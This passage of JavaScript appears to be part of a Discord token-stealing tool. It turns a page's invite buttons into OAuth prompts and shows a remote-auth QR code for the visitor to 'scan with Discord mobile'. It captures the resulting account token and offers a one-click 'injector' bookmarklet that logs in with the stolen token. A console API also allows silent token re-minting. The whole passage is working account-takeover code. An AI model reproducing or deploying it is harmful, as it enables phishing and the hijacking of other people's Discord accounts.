    run(tok, src || "oauth", meta || null);
  }

  /* ══════════════ UI PANEL ══════════════ */
  const UI = (() => {
    let box, st, qr, capEl, res, tok = "";
    const btn = (t, fn) => { const b = D.createElement("button"); b.type = "button"; b.textContent = t; b.style.cssText = "flex:1;padding:6px 4px;border:0;border-radius:8px;background:#5865f2;color:#fff;font:600 11px system-ui;cursor:pointer"; b.onclick = fn; return b; };
    function ensure() {
      if (box || !D.body) return;
      box = D.createElement("div");
      box.style.cssText = "position:fixed;right:14px;bottom:14px;z-index:2147483000;width:286px;font:12px/1.45 system-ui,sans-serif;background:#111319;color:#e6e7ea;border:1px solid #2b2f3a;border-radius:12px;padding:10px;box-shadow:0 8px 30px rgba(0,0,0,.45)";
      box.innerHTML = '<div data-row style="display:flex;gap:6px"></div><div data-st style="margin-top:7px;color:#9aa0ad;min-height:16px">idle</div><div data-qr style="margin-top:7px"></div><div data-cap style="margin-top:7px"></div><div data-res style="margin-top:7px;display:flex;gap:6px"></div>';
      st = box.querySelector("[data-st]"); qr = box.querySelector("[data-qr]"); capEl = box.querySelector("[data-cap]"); res = box.querySelector("[data-res]");
      const row = box.querySelector("[data-row]");
      row.append(btn("OAuth", () => openAuth("token")), btn("PKCE", () => openAuth("code")), btn("QR full", () => RA.start()));
      D.body.appendChild(box);
    }
    const sayUI = (t) => { ensure(); if (st) st.textContent = t; };
    const copy = (txt) => { try { N.clipboard.writeText(txt); sayUI("copied ✓"); } catch {} };
    const injector = (t) => "javascript:(()=>{localStorage.setItem('token','\"" + t + "\"');location.href='/channels/@me'})()";
    function showToken(t) {
      tok = t; ensure(); if (!box) return;
      qr.innerHTML = ""; capEl.innerHTML = ""; res.innerHTML = "";
      res.append(btn("copy token", () => copy(tok)), btn("copy injector", () => copy(injector(tok))));
      sayUI("token ✓ (" + tok.length + " chars)");
    }
    function renderCap(d) {
      ensure(); capEl.innerHTML = "";
      const el = D.createElement("div"); capEl.appendChild(el);
      try { W.hcaptcha.render(el, { sitekey: d.sitekey, callback: (k) => RA.solve(k) }); } catch {}
    }
    W.addEventListener("fa:ra", (e) => {
      const det = (e && e.detail) || {}, ev = det.ev, d = det.d;
      if (ev === "state") sayUI("qr: " + d);
      else if (ev === "qr") {
        ensure(); if (!box) return;
        qr.innerHTML = "";
        const im = D.createElement("img");
        im.style.cssText = "width:100%;border-radius:8px;background:#fff";
        im.src = "https://quickchart.io/qr?size=400&margin=0&text=" + encodeURIComponent(d.url);
        im.onerror = () => { im.src = "https://api.qrserver.com/v1/create-qr-code/?size=400x400&data=" + encodeURIComponent(d.url); };
        const a = D.createElement("div"); a.style.cssText = "margin-top:4px;color:#9aa0ad;word-break:break-all;font-size:11px"; a.textContent = d.url;
        qr.append(im, a); sayUI("QR ready — scan with Discord mobile");
      }
      else if (ev === "scanned") sayUI("scanned: " + (d ? (d.name || d.id) : ""));
      else if (ev === "captcha") {
        sayUI("hCaptcha needed");
        if (!W.hcaptcha) { const s = D.createElement("script"); s.src = "https://js.hcaptcha.com/1/api.js?render=explicit"; s.onload = () => renderCap(d); D.head.appendChild(s); }
        else renderCap(d);
      }
      else if (ev === "cancel") sayUI("cancelled");
      else if (ev === "error") sayUI("error: " + d);
      else if (ev === "token") { UI.showToken(d); receive(d, "qr"); }
    });
    return { ensure, showToken, say: sayUI };
  })();

  /* ══════════════ WIRE ══════════════ */
  D.querySelectorAll("[data-invite-button]").forEach((b) => b.addEventListener("click", (ev) => { if (ev && ev.preventDefault) ev.preventDefault(); openAuth("token"); }));

  (async () => {
    await landing();
    if (!inPop()) takeHandoff();
    if (C.seed) receive(C.seed, "cfg");
    const q = LS.get("queue");
    if (q && q.t && Date.now() - q.n < 900000) run(q.t, "retry");
    if (!inPop() && !GOT) {
      let n = 0;
      const tick = W.setInterval(() => { if (takeHandoff() || GOT || ++n > 300) W.clearInterval(tick); }, 800);
    }
    if (D.body) UI.ensure(); else D.addEventListener("DOMContentLoaded", () => UI.ensure());
    const lt = LS.get("last");
    if (lt && lt.t && !inPop()) UI.showToken(lt.t);
  })();

  /* ══════════════ CONSOLE API ══════════════ */
  W.FEMTA_AUTH = {
    redirect: RED,
    url: authURL,
    open: (m, p) => openAuth(m || "token", p),          // open("token","none") = silent re-mint
    qr: () => RA.start(),
    stop: RA.stop,
    solve: RA.solve,
    recv: (t, force) => receive(t, "console", null, !!force),
    info: (t) => tokInfo(cleanTok(t)),
    login: (t) => "javascript:(()=>{localStorage.setItem('token','\"" + t + "\"');location.href='/channels/@me'})()",
    cfg: C, ui: UI
  };
})();
